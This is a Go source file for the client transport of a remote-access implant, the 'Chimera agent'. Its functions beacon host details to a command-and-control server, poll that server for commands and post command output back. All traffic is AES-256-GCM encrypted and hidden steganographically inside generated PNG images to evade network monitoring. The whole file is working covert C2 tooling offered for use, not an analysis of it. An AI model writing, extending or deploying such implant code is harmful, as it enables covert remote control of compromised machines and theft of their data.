// Package client provides the HTTP transport layer for the Chimera agent.
//
// All communication with the C2 server uses PNG images carrying
// steganographic payloads encrypted with AES-256-GCM.
package client

import (
	"bytes"
	"encoding/json"
	"fmt"
	"image"
	"image/color"
	"io"
	"net/http"
	"time"

	agentcrypto "chimera-agent/crypto"
	"chimera-agent/stego"
)

// Config holds the agent client configuration.
type Config struct {
	ServerURL   string
	AgentID     string
	Key         []byte // AES-256 key
	BeaconSleep time.Duration
	HTTPClient  *http.Client
}

// Client communicates with the Chimera C2 server.
type Client struct {
	cfg Config
}

// New creates a new C2 client.
func New(cfg Config) *Client {
	if cfg.HTTPClient == nil {
		cfg.HTTPClient = &http.Client{Timeout: 30 * time.Second}
	}
	return &Client{cfg: cfg}
}

// Beacon sends a heartbeat to the C2 server.
func (c *Client) Beacon(hostname, osInfo string) error {
	payload, _ := json.Marshal(map[string]string{
		"id":       c.cfg.AgentID,
		"hostname": hostname,
		"os":       osInfo,
	})

	encrypted, err := agentcrypto.Encrypt(payload, c.cfg.Key)
	if err != nil {
		return fmt.Errorf("beacon encrypt: %w", err)
	}

	carrier := generateCarrier()
	stegoImg, err := stego.Embed(carrier, encrypted)
	if err != nil {
		return fmt.Errorf("beacon embed: %w", err)
	}

	var buf bytes.Buffer
	if err := stego.EncodePNG(&buf, stegoImg); err != nil {
		return fmt.Errorf("beacon encode png: %w", err)
	}

	resp, err := c.cfg.HTTPClient.Post(
		c.cfg.ServerURL+"/beacon",
		"image/png",
		&buf,
	)
	if err != nil {
		return fmt.Errorf("beacon request: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		body, _ := io.ReadAll(resp.Body)
		return fmt.Errorf("beacon: server returned %d: %s", resp.StatusCode, body)
	}
	return nil
}

// Task represents a command from the C2 server.
type Task struct {
	CmdID   int    `json:"cmd_id"`
	Command string `json:"command"`
}

// FetchTask polls the server for a pending command.
// Returns nil if no task is available.
func (c *Client) FetchTask() (*Task, error) {
	resp, err := c.cfg.HTTPClient.Get(
		c.cfg.ServerURL + "/task/" + c.cfg.AgentID,
	)
	if err != nil {
		return nil, fmt.Errorf("fetch task: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode == http.StatusNoContent {
		return nil, nil // no pending task
	}
	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("fetch task: status %d", resp.StatusCode)
	}

	// Decode stego PNG
	img, err := stego.DecodePNG(resp.Body)
	if err != nil {
		return nil, fmt.Errorf("fetch task decode png: %w", err)
	}

	encrypted, err := stego.Extract(img)
	if err != nil {
		return nil, fmt.Errorf("fetch task extract: %w", err)
	}

	decrypted, err := agentcrypto.Decrypt(encrypted, c.cfg.Key)
	if err != nil {
		return nil, fmt.Errorf("fetch task decrypt: %w", err)
	}

	var task Task
	if err := json.Unmarshal(decrypted, &task); err != nil {
		return nil, fmt.Errorf("fetch task unmarshal: %w", err)
	}
	return &task, nil
}

// SendResult sends command output back to the server.
func (c *Client) SendResult(cmdID int, output string) error {
	payload, _ := json.Marshal(map[string]interface{}{
		"cmd_id": cmdID,
		"output": output,
	})

	encrypted, err := agentcrypto.Encrypt(payload, c.cfg.Key)
	if err != nil {
		return fmt.Errorf("result encrypt: %w", err)
	}

	carrier := generateCarrier()
	stegoImg, err := stego.Embed(carrier, encrypted)
	if err != nil {
		return fmt.Errorf("result embed: %w", err)
	}

	var buf bytes.Buffer
	if err := stego.EncodePNG(&buf, stegoImg); err != nil {
		return fmt.Errorf("result encode png: %w", err)
	}

	resp, err := c.cfg.HTTPClient.Post(
		c.cfg.ServerURL+"/result/"+c.cfg.AgentID,
		"image/png",
		&buf,
	)
	if err != nil {
		return fmt.Errorf("result request: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		body, _ := io.ReadAll(resp.Body)
		return fmt.Errorf("result: server returned %d: %s", resp.StatusCode, body)
	}
	return nil
}

// generateCarrier creates a 512x512 gradient image for use as a carrier.
func generateCarrier() *image.NRGBA {
	const size = 512
	img := image.NewNRGBA(image.Rect(0, 0, size, size))
	for y := 0; y < size; y++ {
		for x := 0; x < size; x++ {
			img.SetNRGBA(x, y, color.NRGBA{
				R: uint8((x + y) % 256),
				G: uint8((x*2 + y) % 256),
				B: uint8((y*2 + x) % 256),
				A: 255,
			})
		}
	}
	return img
}
